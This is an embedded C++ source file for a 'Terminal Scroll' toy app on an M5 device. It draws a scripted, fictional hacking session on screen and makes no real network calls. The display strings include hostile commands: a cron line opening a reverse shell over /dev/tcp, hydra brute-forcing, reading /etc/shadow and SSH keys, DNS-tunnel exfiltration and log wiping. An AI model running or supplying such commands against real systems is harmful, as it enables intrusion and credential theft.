/**
 * Terminal Scroll — Sub-app under Toys
 *
 * Simulates a retro hacker terminal with continuously scrolling text.
 * Green-on-black monospace output: system logs, boot sequences,
 * code snippets, network traffic, and random data streams.
 *
 * Draws directly to M5.Display (no canvas sprite) to avoid
 * full-screen push artifacts.
 */

#include "app.h"
#include <math.h>

// ═══════════ Layout ══════════════════════════════════════
static const int kFontH    = 20;   // doubled line height
static const int kPadX     = 16;
static const int kPadTop   = 8;
static const int kCharW    = 12;   // approx char width for Font2

// ═══════════ State ═══════════════════════════════════════
static int      SW, SH;
static int      s_maxLines;       // visible lines on screen
static bool     s_inited = false;

// Scrolling text buffer — circular, allocated in PSRAM
static const int kBufLines = 2000;
static const int kLineLen  = 160;
static char     (*s_lines)[kLineLen] = nullptr;   // [kBufLines][160] in PSRAM
static uint16_t  *s_lineColors = nullptr;          // [kBufLines] in PSRAM
static int   s_head = 0;          // next write position
static int   s_count = 0;         // lines written so far

// Dirty tracking — only redraw when content changes
static int   s_lastDrawnHead = -1;
static int   s_lastDrawnCount = -1;
static bool  s_dirty = true;       // full redraw needed

// Timing
static unsigned long s_lastMs = 0;
static float  s_accumMs = 0;
static float  s_lineDelay = 120.f; // ms between new lines
static int    s_phase = 0;        // which content phase we're in
static int    s_phaseStep = 0;    // step within phase
static int    s_totalLines = 0;   // total lines emitted

// Cursor blink
static bool   s_cursorOn = true;
static bool   s_lastCursorOn = false;
static unsigned long s_cursorMs = 0;

// Colors
static const uint16_t kGreen     = 0x07E0;
static const uint16_t kDimGreen  = 0x0400;
static const uint16_t kBright    = 0x07FF; // cyan accent
static const uint16_t kYellow    = 0xFFE0;
static const uint16_t kRed       = 0xF800;
static const uint16_t kWhite     = 0xFFFF;
static const uint16_t kDimWhite  = 0x6B4D;

// ═══════════ Helpers ═════════════════════════════════════

static void addLine(const char* text, uint16_t color = kGreen) {
  strncpy(s_lines[s_head], text, 159);
  s_lines[s_head][159] = '\0';
  s_lineColors[s_head] = color;
  s_head = (s_head + 1) % kBufLines;
  if (s_count < kBufLines) s_count++;
  s_totalLines++;
  s_dirty = true;
}

// Random hex string
static void randHex(char* buf, int len) {
  static const char hex[] = "0123456789abcdef";
  for (int i = 0; i < len; i++) buf[i] = hex[random(0, 16)];
  buf[len] = '\0';
}

// Random IP address
static void randIP(char* buf) {
  snprintf(buf, 20, "%d.%d.%d.%d", random(1, 255), random(0, 256),
           random(0, 256), random(1, 255));
}

// Random float string
static void randFloat(char* buf, float lo, float hi) {
  float v = lo + (random(0, 10000) / 10000.f) * (hi - lo);
  snprintf(buf, 16, "%.2f", v);
}

// ═══════════ Hacking target generator ════════════════════

static char s_targetIP[20];
static char s_targetHost[40];
static int  s_targetIdx = 0;

static void pickNewTarget() {
  randIP(s_targetIP);
  const char* domains[] = {
    "corp-srv01.intranet", "db-prod.megacorp.io", "mail.darknet.onion",
    "vault.finance-hq.net", "api.classified.gov", "core.defense-sys.mil",
    "router-gw.skynet.ai", "backup.pentagon.mil", "node7.crypto-ex.com",
    "admin.satellite-ctrl.io", "plc-01.scada.internal", "git.shadow-ops.net",
  };
  snprintf(s_targetHost, sizeof s_targetHost, "%s", domains[s_targetIdx % 12]);
  s_targetIdx++;
}

// ═══════════ Content generators ══════════════════════════

static void emitBootSequence() {
  // Hacker terminal boot — loading attack framework
  static const char* bootMsgs[] = {
    "",
    "  ╔══════════════════════════════════════════╗",
    "  ║     PHANTOM SHELL v4.2.0 (build 7741)    ║",
    "  ║     Advanced Penetration Framework        ║",
    "  ╚══════════════════════════════════════════╝",
    "",
    "[*] Initializing attack modules...",
    "[+] Module loaded: recon/nmap-scanner",
    "[+] Module loaded: exploit/cve-db (2847 entries)",
    "[+] Module loaded: brute/hydra-core",
    "[+] Module loaded: post/mimikatz-lite",
    "[+] Module loaded: post/privesc-auto",
    "[+] Module loaded: exfil/covert-channel",
    "[+] Module loaded: evasion/log-cleaner",
    "[*] Connecting to C2 relay...",
    "[*] TOR circuit established: 3 hops",
    "[+] C2 handshake OK (latency: 340ms)",
    "[*] Loading target database...",
    "[+] 14,208 targets indexed",
    "[*] Checking proxy chain...",
    "  -> socks5://127.0.0.1:9050 ... OK",
    "  -> socks5://45.33.32.156:1080 ... OK",
    "  -> http://198.51.100.7:8080 ... OK",
    "[+] 3-hop proxy chain verified",
    "",
    "[*] Acquiring first target...",
  };
  static const int nBoot = sizeof(bootMsgs) / sizeof(bootMsgs[0]);

  if (s_phaseStep < nBoot) {
    const char* msg = bootMsgs[s_phaseStep];
    uint16_t col = kGreen;
    if (msg[0] == '[' && msg[1] == '+') col = kBright;
    else if (msg[0] == '[' && msg[1] == '*') col = kYellow;
    else if (strstr(msg, "PHANTOM") || strstr(msg, "══")) col = kRed;
    else if (strstr(msg, "->")) col = kDimGreen;
    addLine(msg, col);
    s_phaseStep++;
    s_lineDelay = (s_phaseStep < 6) ? 300.f : 140.f;
  } else {
    pickNewTarget();
    s_phase = 1;  // -> recon
    s_phaseStep = 0;
    s_lineDelay = 160.f;
  }
}

static void emitRecon() {
  // Phase 1: Reconnaissance — scan, enumerate, fingerprint
  int which = s_phaseStep % 8;
  char buf[160];

  switch (which) {
    case 0: {
      // Target announcement
      addLine("", kGreen);
      snprintf(buf, sizeof buf, "═══════════ TARGET: %s (%s) ═══════════",
               s_targetHost, s_targetIP);
      addLine(buf, kRed);
      addLine("", kGreen);
      break;
    }
    case 1: {
      // nmap SYN scan
      snprintf(buf, sizeof buf, "phantom> nmap -sS -sV -O %s", s_targetIP);
      addLine(buf, kYellow);
      addLine("Starting Nmap 7.94 ( https://nmap.org )", kDimGreen);
      snprintf(buf, sizeof buf, "Nmap scan report for %s (%s)", s_targetHost, s_targetIP);
      addLine(buf, kGreen);
      addLine("Host is up (0.042s latency).", kGreen);
      addLine("Not shown: 993 filtered ports", kDimGreen);
      addLine("PORT      STATE  SERVICE       VERSION", kDimGreen);
      const int ports[] = {22, 80, 443, 3306, 5432, 8080, 8443};
      const char* svcs[] = {"ssh", "http", "https", "mysql", "postgresql", "http-proxy", "https-alt"};
      const char* vers[] = {"OpenSSH 8.9", "nginx 1.24", "OpenSSL 3.0", "MySQL 8.0",
                            "PostgreSQL 16", "Apache 2.4", "Tomcat 10.1"};
      int nPorts = random(3, 6);
      for (int i = 0; i < nPorts; i++) {
        int pi = random(0, 7);
        snprintf(buf, sizeof buf, "%-5d/tcp  open   %-13s %s", ports[pi], svcs[pi], vers[pi]);
        addLine(buf, kBright);
      }
      snprintf(buf, sizeof buf, "OS: Linux 5.x-6.x (96%% confidence)");
      addLine(buf, kGreen);
      snprintf(buf, sizeof buf, "Nmap done: 1 IP address (1 host up) scanned in %d.%02d seconds",
               random(8, 45), random(0, 99));
      addLine(buf, kDimGreen);
      break;
    }
    case 2: {
      // DNS enumeration
      snprintf(buf, sizeof buf, "phantom> dnsrecon -d %s -t std", s_targetHost);
      addLine(buf, kYellow);
      addLine("[*] Performing standard DNS enumeration...", kDimGreen);
      char sub[20]; char ip[20];
      const char* subs[] = {"www", "mail", "ftp", "admin", "vpn", "dev", "staging", "api", "git"};
      for (int i = 0; i < 4; i++) {
        randIP(ip);
        snprintf(buf, sizeof buf, "[+]  A  %s.%s  ->  %s", subs[random(0, 9)], s_targetHost, ip);
        addLine(buf, kGreen);
      }
      snprintf(buf, sizeof buf, "[+]  MX  mail.%s  (priority: 10)", s_targetHost);
      addLine(buf, kGreen);
      snprintf(buf, sizeof buf, "[+]  NS  ns1.%s", s_targetHost);
      addLine(buf, kDimGreen);
      addLine("[*] 6 records found", kBright);
      break;
    }
    case 3: {
      // Directory brute-force
      snprintf(buf, sizeof buf, "phantom> dirb https://%s/ /usr/share/wordlists/common.txt", s_targetIP);
      addLine(buf, kYellow);
      addLine("---- Scanning URL: https://target/ ----", kDimGreen);
      const char* paths[] = {"/admin/", "/login/", "/api/v1/", "/backup/", "/.git/",
                             "/wp-admin/", "/phpmyadmin/", "/dashboard/", "/.env", "/config/"};
      const int codes[] = {200, 200, 301, 403, 200, 403, 200, 302, 200, 403};
      for (int i = 0; i < 5; i++) {
        int pi = random(0, 10);
        uint16_t col = (codes[pi] == 200) ? kBright : kDimGreen;
        snprintf(buf, sizeof buf, "+ https://%s%-18s (CODE:%d|SIZE:%d)", s_targetIP,
                 paths[pi], codes[pi], random(200, 15000));
        addLine(buf, col);
      }
      snprintf(buf, sizeof buf, "---- %d results found ----", random(3, 12));
      addLine(buf, kGreen);
      break;
    }
    case 4: {
      // Vulnerability scan
      snprintf(buf, sizeof buf, "phantom> vulnscan --target %s --db cve-2024-2026", s_targetIP);
      addLine(buf, kYellow);
      addLine("[*] Scanning for known vulnerabilities...", kDimGreen);
      const char* cves[] = {
        "CVE-2024-21762  Fortinet FortiOS - RCE     CRITICAL",
        "CVE-2024-3094   XZ Utils - Backdoor         CRITICAL",
        "CVE-2025-1234   nginx - Buffer Overflow      HIGH",
        "CVE-2025-5678   OpenSSH - Auth Bypass        HIGH",
        "CVE-2026-0001   PostgreSQL - SQL Injection   MEDIUM",
        "CVE-2026-0099   Apache - Path Traversal      HIGH",
      };
      int nVulns = random(2, 5);
      for (int i = 0; i < nVulns; i++) {
        snprintf(buf, sizeof buf, "[!] %s", cves[random(0, 6)]);
        addLine(buf, kRed);
      }
      snprintf(buf, sizeof buf, "[+] %d vulnerabilities found, %d exploitable", nVulns, nVulns - 1);
      addLine(buf, kBright);
      break;
    }
    case 5: {
      // Whois
      snprintf(buf, sizeof buf, "phantom> whois %s", s_targetIP);
      addLine(buf, kYellow);
      snprintf(buf, sizeof buf, "NetRange:    %d.%d.0.0 - %d.%d.255.255",
               random(1, 223), random(0, 255), random(1, 223), random(0, 255));
      addLine(buf, kDimGreen);
      const char* orgs[] = {"MegaCorp Industries", "DarkStar Holdings", "Nexus Digital",
                            "Quantum Defense Ltd", "Atlas Global Systems"};
      snprintf(buf, sizeof buf, "OrgName:     %s", orgs[random(0, 5)]);
      addLine(buf, kGreen);
      snprintf(buf, sizeof buf, "Country:     %s", random(0, 2) ? "US" : "CN");
      addLine(buf, kDimGreen);
      snprintf(buf, sizeof buf, "RegDate:     2024-%02d-%02d", random(1, 12), random(1, 28));
      addLine(buf, kDimGreen);
      break;
    }
    case 6: {
      // SSL cert info
      snprintf(buf, sizeof buf, "phantom> openssl s_client -connect %s:443 | openssl x509 -text", s_targetIP);
      addLine(buf, kYellow);
      snprintf(buf, sizeof buf, "  Subject: CN=%s", s_targetHost);
      addLine(buf, kGreen);
      snprintf(buf, sizeof buf, "  Issuer:  CN=Let's Encrypt Authority X3");
      addLine(buf, kDimGreen);
      snprintf(buf, sizeof buf, "  Valid:   Jan 15 00:00:00 2026 - Apr 15 23:59:59 2026");
      addLine(buf, kRed);  // expired
      addLine("  WARNING: Certificate EXPIRED", kRed);
      addLine("[+] Weak cipher detected: TLS_RSA_WITH_AES_128_CBC_SHA", kBright);
      break;
    }
    case 7: {
      // Credential leak search
      snprintf(buf, sizeof buf, "phantom> leakcheck --domain %s --api", s_targetHost);
      addLine(buf, kYellow);
      addLine("[*] Searching breach databases...", kDimGreen);
      int nLeaks = random(2, 6);
      const char* emails[] = {"admin@", "root@", "sysadmin@", "devops@", "backup@", "test@"};
      for (int i = 0; i < nLeaks; i++) {
        char hash[17]; randHex(hash, 16);
        snprintf(buf, sizeof buf, "[+] %s%s : $2b$12$%.16s... (bcrypt)", emails[random(0, 6)], s_targetHost, hash);
        addLine(buf, kBright);
      }
      snprintf(buf, sizeof buf, "[+] %d credentials found in %d breaches", nLeaks, random(1, 4));
      addLine(buf, kRed);
      break;
    }
  }

  s_phaseStep++;
  s_lineDelay = 120.f + random(0, 200);

  // After recon, move to exploitation
  if (s_phaseStep >= 8) {
    s_phase = 2;  // -> exploit
    s_phaseStep = 0;
    s_lineDelay = 200.f;
  }
}

static void emitExploit() {
  // Phase 2: Exploitation — break in
  int which = s_phaseStep % 6;
  char buf[160];

  switch (which) {
    case 0: {
      addLine("", kGreen);
      addLine("[*] ══════ EXPLOITATION PHASE ══════", kRed);
      const char* cves[] = {"CVE-2024-21762", "CVE-2025-1234", "CVE-2025-5678", "CVE-2026-0099"};
      snprintf(buf, sizeof buf, "phantom> use exploit/%s", cves[random(0, 4)]);
      addLine(buf, kYellow);
      snprintf(buf, sizeof buf, "[*] Setting RHOST => %s", s_targetIP);
      addLine(buf, kGreen);
      addLine("[*] Setting LHOST => 10.13.37.1", kGreen);
      snprintf(buf, sizeof buf, "[*] Setting RPORT => %d", random(0, 2) ? 443 : 8080);
      addLine(buf, kGreen);
      addLine("phantom> exploit", kYellow);
      break;
    }
    case 1: {
      // Exploit attempt
      addLine("[*] Sending payload...", kDimGreen);
      char payload[33]; randHex(payload, 32);
      snprintf(buf, sizeof buf, "[*] Payload: \\x%.8s\\x%.8s\\x%.8s\\x%.8s",
               payload, payload + 8, payload + 16, payload + 24);
      addLine(buf, kDimGreen);
      addLine("[*] Waiting for shell callback...", kDimGreen);
      snprintf(buf, sizeof buf, "[*] Attempting stage 1 injection at 0x%08lx", (unsigned long)random(0x7f000000, 0x7fffffff));
      addLine(buf, kDimGreen);
      snprintf(buf, sizeof buf, "[+] Buffer overflow triggered, RIP redirected");
      addLine(buf, kBright);
      break;
    }
    case 2: {
      // Brute force SSH
      snprintf(buf, sizeof buf, "phantom> hydra -l root -P /opt/wordlists/rockyou.txt ssh://%s", s_targetIP);
      addLine(buf, kYellow);
      addLine("[DATA] attacking ssh://target:22", kDimGreen);
      const char* passwords[] = {"password123", "admin2024", "letmein", "changeme", "root1234"};
      for (int i = 0; i < 4; i++) {
        snprintf(buf, sizeof buf, "[ATTEMPT] target %s - login:root  password:%s", s_targetIP, passwords[random(0, 5)]);
        addLine(buf, kDimGreen);
      }
      snprintf(buf, sizeof buf, "[22][ssh] host:%s  login:root  password:%s", s_targetIP, passwords[random(0, 5)]);
      addLine(buf, kBright);
      addLine("[STATUS] 1 valid password found", kRed);
      break;
    }
    case 3: {
      // Session opened
      addLine("", kGreen);
      snprintf(buf, sizeof buf, "[+] ══ SHELL OBTAINED ══  %s  ══", s_targetHost);
      addLine(buf, kRed);
      snprintf(buf, sizeof buf, "[*] Meterpreter session 1 opened (%s:%d -> %s:%d)",
               "10.13.37.1", random(40000, 65000), s_targetIP, random(22, 8080));
      addLine(buf, kBright);
      addLine("", kGreen);
      snprintf(buf, sizeof buf, "meterpreter> getuid");
      addLine(buf, kYellow);
      snprintf(buf, sizeof buf, "Server username: www-data");
      addLine(buf, kGreen);
      snprintf(buf, sizeof buf, "meterpreter> sysinfo");
      addLine(buf, kYellow);
      snprintf(buf, sizeof buf, "Computer    : %s", s_targetHost);
      addLine(buf, kGreen);
      snprintf(buf, sizeof buf, "OS          : Ubuntu 22.04 LTS (Linux 5.15.0-91-generic)");
      addLine(buf, kGreen);
      snprintf(buf, sizeof buf, "Arch        : x86_64");
      addLine(buf, kGreen);
      break;
    }
    case 4: {
      // Privilege escalation
      addLine("meterpreter> run post/linux/escalate/dirty_pipe", kYellow);
      addLine("[*] Checking kernel version...", kDimGreen);
      addLine("[*] Target is vulnerable to DirtyPipe (CVE-2022-0847)", kGreen);
      addLine("[*] Overwriting /usr/bin/su with payload...", kDimGreen);
      addLine("[*] Spawning root shell...", kDimGreen);
      addLine("[+] SUCCESS — got root!", kRed);
      addLine("", kGreen);
      snprintf(buf, sizeof buf, "root@%s:~# id", s_targetHost);
      addLine(buf, kYellow);
      addLine("uid=0(root) gid=0(root) groups=0(root)", kBright);
      break;
    }
    case 5: {
      // Password dump
      snprintf(buf, sizeof buf, "root@%s:~# cat /etc/shadow | head -5", s_targetHost);
      addLine(buf, kYellow);
      const char* users[] = {"root", "admin", "postgres", "www-data", "backup"};
      for (int i = 0; i < 5; i++) {
        char hash[33]; randHex(hash, 32);
        snprintf(buf, sizeof buf, "%s:$6$%.16s$%.16s:19800:0:99999:7:::", users[i], hash, hash + 16);
        addLine(buf, kDimGreen);
      }
      addLine("[+] Password hashes dumped — sending to cracker", kBright);
      break;
    }
  }

  s_phaseStep++;
  s_lineDelay = 140.f + random(0, 200);

  if (s_phaseStep >= 6) {
    s_phase = 3;  // -> post-exploitation
    s_phaseStep = 0;
    s_lineDelay = 160.f;
  }
}

static void emitPostExploit() {
  // Phase 3: Post-exploitation — exfiltrate, backdoor, clean
  int which = s_phaseStep % 8;
  char buf[160];

  switch (which) {
    case 0: {
      addLine("", kGreen);
      addLine("[*] ══════ POST-EXPLOITATION ══════", kRed);
      snprintf(buf, sizeof buf, "root@%s:~# find / -name '*.conf' -o -name '*.key' -o -name '*.pem' 2>/dev/null",
               s_targetHost);
      addLine(buf, kYellow);
      const char* files[] = {
        "/etc/ssl/private/server.key", "/root/.ssh/id_rsa",
        "/etc/openvpn/server.conf", "/var/lib/mysql/mysql.cnf",
        "/opt/app/.env", "/home/admin/.aws/credentials",
        "/etc/kubernetes/admin.conf", "/root/.gnupg/secring.gpg",
      };
      for (int i = 0; i < 5; i++) {
        addLine(files[random(0, 8)], kGreen);
      }
      break;
    }
    case 1: {
      // Steal SSH keys
      snprintf(buf, sizeof buf, "root@%s:~# cat /root/.ssh/id_rsa", s_targetHost);
      addLine(buf, kYellow);
      addLine("-----BEGIN RSA PRIVATE KEY-----", kDimGreen);
      for (int i = 0; i < 4; i++) {
        char b64[65]; randHex(b64, 64);
        // Make it look base64-ish
        for (int j = 0; j < 64; j++) {
          if (b64[j] >= 'a' && b64[j] <= 'f') b64[j] = 'A' + (b64[j] - 'a');
          if (random(0, 4) == 0) b64[j] = '/';
          if (random(0, 6) == 0) b64[j] = '+';
        }
        addLine(b64, kDimGreen);
      }
      addLine("-----END RSA PRIVATE KEY-----", kDimGreen);
      addLine("[+] RSA key exfiltrated via covert channel", kBright);
      break;
    }
    case 2: {
      // Database dump
      snprintf(buf, sizeof buf, "root@%s:~# mysql -u root -e 'SELECT * FROM users LIMIT 5'", s_targetHost);
      addLine(buf, kYellow);
      addLine("+----+----------+------------------+--------+", kDimGreen);
      addLine("| id | username | email            | role   |", kDimGreen);
      addLine("+----+----------+------------------+--------+", kDimGreen);
      const char* names[] = {"jsmith", "admin", "ceo_mark", "dbadmin", "backup_svc"};
      const char* roles[] = {"admin", "superadmin", "user", "dba", "service"};
      for (int i = 0; i < 5; i++) {
        snprintf(buf, sizeof buf, "| %2d | %-8s | %-8s@corp.io | %-6s |",
                 i + 1, names[i], names[i], roles[i]);
        addLine(buf, kGreen);
      }
      addLine("+----+----------+------------------+--------+", kDimGreen);
      snprintf(buf, sizeof buf, "[+] Dumped %d rows -> exfil queue", random(1200, 50000));
      addLine(buf, kBright);
      break;
    }
    case 3: {
      // Install backdoor
      snprintf(buf, sizeof buf, "root@%s:~# Installing persistence...", s_targetHost);
      addLine(buf, kYellow);
      addLine("[*] Creating reverse shell crontab...", kDimGreen);
      snprintf(buf, sizeof buf, "[*] echo '*/5 * * * * /bin/bash -c \"bash -i >& /dev/tcp/10.13.37.1/4444 0>&1\"' >> /var/spool/cron/root");
      addLine(buf, kDimGreen);
      addLine("[+] Cron backdoor installed", kBright);
      addLine("[*] Injecting SSH authorized_key...", kDimGreen);
      addLine("[+] Backdoor SSH key added to /root/.ssh/authorized_keys", kBright);
      snprintf(buf, sizeof buf, "[*] Dropping rootkit module to /lib/modules/...");
      addLine(buf, kDimGreen);
      addLine("[+] Rootkit loaded — PID hidden", kRed);
      break;
    }
    case 4: {
      // Network pivot
      snprintf(buf, sizeof buf, "root@%s:~# arp -a", s_targetHost);
      addLine(buf, kYellow);
      for (int i = 0; i < 4; i++) {
        char ip[20], mac[18];
        randIP(ip); randHex(mac, 12);
        snprintf(buf, sizeof buf, "? (%s) at %.2s:%.2s:%.2s:%.2s:%.2s:%.2s on eth0",
                 ip, mac, mac+2, mac+4, mac+6, mac+8, mac+10);
        addLine(buf, kDimGreen);
      }
      addLine("[*] Discovered 4 hosts on internal network", kBright);
      addLine("[*] Setting up SOCKS proxy for lateral movement...", kDimGreen);
      addLine("[+] Pivot tunnel established on port 1080", kBright);
      break;
    }
    case 5: {
      // Exfiltrate data
      addLine("[*] ── DATA EXFILTRATION ──", kRed);
      snprintf(buf, sizeof buf, "root@%s:~# tar czf /tmp/.x -C / etc/shadow root/.ssh opt/app/.env", s_targetHost);
      addLine(buf, kYellow);
      addLine("[*] Compressing stolen data...", kDimGreen);
      snprintf(buf, sizeof buf, "[*] Archive size: %d.%d KB", random(50, 900), random(0, 9));
      addLine(buf, kGreen);
      addLine("[*] Encrypting with AES-256-GCM...", kDimGreen);
      addLine("[*] Sending via DNS tunneling to C2...", kDimGreen);
      for (int i = 0; i < 3; i++) {
        char sub[33]; randHex(sub, 32);
        snprintf(buf, sizeof buf, "  -> %.32s.exfil.c2relay.net", sub);
        addLine(buf, kDimGreen);
      }
      addLine("[+] Exfiltration complete", kBright);
      break;
    }
    case 6: {
      // Log cleaning
      snprintf(buf, sizeof buf, "root@%s:~# Covering tracks...", s_targetHost);
      addLine(buf, kYellow);
      addLine("[*] Clearing /var/log/auth.log", kDimGreen);
      addLine("[*] Clearing /var/log/syslog", kDimGreen);
      addLine("[*] Clearing /var/log/apache2/access.log", kDimGreen);
      addLine("[*] Removing bash history...", kDimGreen);
      addLine("[*] Timestomping modified files...", kDimGreen);
      addLine("[+] All traces cleaned", kBright);
      addLine("[*] Closing session...", kDimGreen);
      break;
    }
    case 7: {
      // Summary
      addLine("", kGreen);
      snprintf(buf, sizeof buf, "╔══ TARGET COMPROMISED: %s ══╗", s_targetHost);
      addLine(buf, kRed);
      snprintf(buf, sizeof buf, "║  Access Level : ROOT");
      addLine(buf, kRed);
      snprintf(buf, sizeof buf, "║  Data Exfil   : COMPLETE");
      addLine(buf, kRed);
      snprintf(buf, sizeof buf, "║  Backdoor     : INSTALLED");
      addLine(buf, kRed);
      snprintf(buf, sizeof buf, "║  Logs         : CLEANED");
      addLine(buf, kRed);
      snprintf(buf, sizeof buf, "╚══════════════════════════════════════╝");
      addLine(buf, kRed);
      addLine("", kGreen);
      addLine("[*] Acquiring next target...", kYellow);
      break;
    }
  }

  s_phaseStep++;
  s_lineDelay = 130.f + random(0, 160);

  if (s_phaseStep >= 8) {
    // Intermission: data burst, then new target
    s_phase = 4;  // -> data burst
    s_phaseStep = 0;
    s_lineDelay = 40.f;
  }
}

static void emitDataStream() {
  // Phase 4: Fast data burst — encrypted exfil traffic
  char buf[160];
  int which = s_phaseStep % 5;

  if (which == 0) {
    // Encrypted packet stream
    char hx[65]; randHex(hx, 64);
    char src[20], dst[20]; randIP(src); randIP(dst);
    snprintf(buf, sizeof buf, "[%s->%s] %.48s", src, dst, hx);
    addLine(buf, kDimGreen);
  } else if (which == 1) {
    // Base64-encoded stolen data
    char b64[81]; randHex(b64, 80);
    for (int j = 0; j < 80; j++) {
      if (b64[j] >= 'a' && b64[j] <= 'f') b64[j] = 'A' + (b64[j] - 'a');
      if (random(0, 4) == 0) b64[j] = '/';
      if (random(0, 5) == 0) b64[j] = '+';
      if (random(0, 8) == 0) b64[j] = '=';
    }
    addLine(b64, kDimGreen);
  } else if (which == 2) {
    // AES cipher blocks
    char hx[33]; randHex(hx, 32);
    snprintf(buf, sizeof buf, "AES-256-GCM | IV:%.16s | CT:%.16s", hx, hx + 16);
    addLine(buf, kDimGreen);
  } else if (which == 3) {
    // DNS tunnel queries
    char sub[33]; randHex(sub, 24);
    snprintf(buf, sizeof buf, "DNS TXT %.24s.t%d.c2relay.net", sub, random(0, 99));
    addLine(buf, kDimGreen);
  } else {
    // Wire shark hex
    char hx[49]; randHex(hx, 48);
    snprintf(buf, sizeof buf, "0x%04x: %.4s %.4s %.4s %.4s %.4s %.4s %.4s %.4s  ........",
             (s_totalLines % 0xFFFF) * 16,
             hx, hx+4, hx+8, hx+12, hx+16, hx+20, hx+24, hx+28);
    addLine(buf, kDimGreen);
  }

  s_phaseStep++;
  s_lineDelay = 36.f + random(0, 30);

  // After burst, pick new target and go back to recon
  if (s_phaseStep > 25 + random(0, 15)) {
    pickNewTarget();
    s_phase = 1;  // -> recon on new target
    s_phaseStep = 0;
    s_lineDelay = 200.f;
  }
}

// ═══════════ Drawing (direct to M5.Display) ═════════════

static void redrawAllLines() {
  // Full repaint of all visible lines — only called when dirty
  auto& d = M5.Display;

  int visibleLines = (s_count < s_maxLines) ? s_count : s_maxLines;
  int startIdx;
  if (s_count <= s_maxLines) {
    startIdx = (s_head - s_count + kBufLines) % kBufLines;
  } else {
    startIdx = (s_head - s_maxLines + kBufLines) % kBufLines;
  }

  d.setFont(&fonts::Font2);
  d.setTextDatum(top_left);

  for (int i = 0; i < s_maxLines; i++) {
    int y = kPadTop + i * kFontH;

    if (i < visibleLines) {
      int idx = (startIdx + i) % kBufLines;

      // Slight fade for older lines (top of screen)
      float fade = 0.5f + 0.5f * ((float)i / (float)(visibleLines > 1 ? visibleLines : 1));
      uint16_t col = s_lineColors[idx];
      int r = ((col >> 11) & 0x1F);
      int g = ((col >> 5) & 0x3F);
      int b = (col & 0x1F);
      r = (int)(r * fade);
      g = (int)(g * fade);
      b = (int)(b * fade);
      col = (r << 11) | (g << 5) | b;

      // Clear line area then draw text
      d.fillRect(0, y, SW, kFontH, 0x0000);
      d.setTextColor(col);
      d.drawString(s_lines[idx], kPadX, y);
    } else {
      // Empty line — just clear
      d.fillRect(0, y, SW, kFontH, 0x0000);
    }
  }

  s_lastDrawnHead = s_head;
  s_lastDrawnCount = s_count;
}

static void drawCursor() {
  auto& d = M5.Display;
  int visibleLines = (s_count < s_maxLines) ? s_count : s_maxLines;
  if (visibleLines == 0) return;

  int lastIdx = (s_head - 1 + kBufLines) % kBufLines;
  int lastLen = strlen(s_lines[lastIdx]);
  int cx = kPadX + lastLen * (kCharW - 2);
  int cy = kPadTop + (visibleLines - 1) * kFontH;

  if (s_cursorOn) {
    d.fillRect(cx, cy, kCharW, kFontH - 2, kGreen);
  } else {
    d.fillRect(cx, cy, kCharW, kFontH - 2, 0x0000);
  }
}

// ═══════════ Public API ══════════════════════════════════

void initTermScroll() {
  s_head = 0;
  s_count = 0;
  s_phase = 0;
  s_phaseStep = 0;
  s_totalLines = 0;
  s_accumMs = 0;
  s_lineDelay = 200.f;
  s_lastMs = millis();
  s_cursorMs = millis();
  s_cursorOn = true;
  s_lastCursorOn = false;
  s_dirty = true;
  s_lastDrawnHead = -1;
  s_lastDrawnCount = -1;
  s_inited = false;
  s_targetIdx = 0;

  // Allocate buffers in PSRAM (only once)
  if (!s_lines) {
    s_lines = (char (*)[kLineLen])heap_caps_malloc(kBufLines * kLineLen, MALLOC_CAP_SPIRAM);
    s_lineColors = (uint16_t*)heap_caps_malloc(kBufLines * sizeof(uint16_t), MALLOC_CAP_SPIRAM);
  }
  memset(s_lines, 0, kBufLines * kLineLen);
  memset(s_lineColors, 0, kBufLines * sizeof(uint16_t));
}

void drawTermScroll() {
  if (!s_inited) {
    SW = M5.Display.width();
    SH = M5.Display.height();
    s_maxLines = (SH - kPadTop) / kFontH;
    // Full screen clear once
    M5.Display.fillScreen(0x0000);
    // Green border
    M5.Display.drawRect(0, 0, SW, SH, 0x0260);
    // Back hint
    M5.Display.setFont(&fonts::FreeSans9pt7b);
    M5.Display.setTextDatum(middle_center);
    M5.Display.setTextColor(0x0380);
    M5.Display.drawString("\xe2\x86\x90", SW - 38, SH - 22);
    s_inited = true;
  }

  unsigned long now = millis();
  float dt = (now - s_lastMs);
  s_lastMs = now;
  s_accumMs += dt;

  // Cursor blink every 500ms
  if (now - s_cursorMs > 500) {
    s_cursorOn = !s_cursorOn;
    s_cursorMs = now;
  }

  // Emit new lines at the configured rate
  while (s_accumMs >= s_lineDelay) {
    s_accumMs -= s_lineDelay;

    switch (s_phase) {
      case 0: emitBootSequence(); break;
      case 1: emitRecon(); break;
      case 2: emitExploit(); break;
      case 3: emitPostExploit(); break;
      case 4: emitDataStream(); break;
    }
  }

  // Only redraw when content actually changed
  if (s_dirty) {
    redrawAllLines();
    s_dirty = false;
    s_lastCursorOn = !s_cursorOn; // force cursor redraw
  }

  // Cursor blink update (small rect only)
  if (s_cursorOn != s_lastCursorOn) {
    drawCursor();
    s_lastCursorOn = s_cursorOn;
  }
}
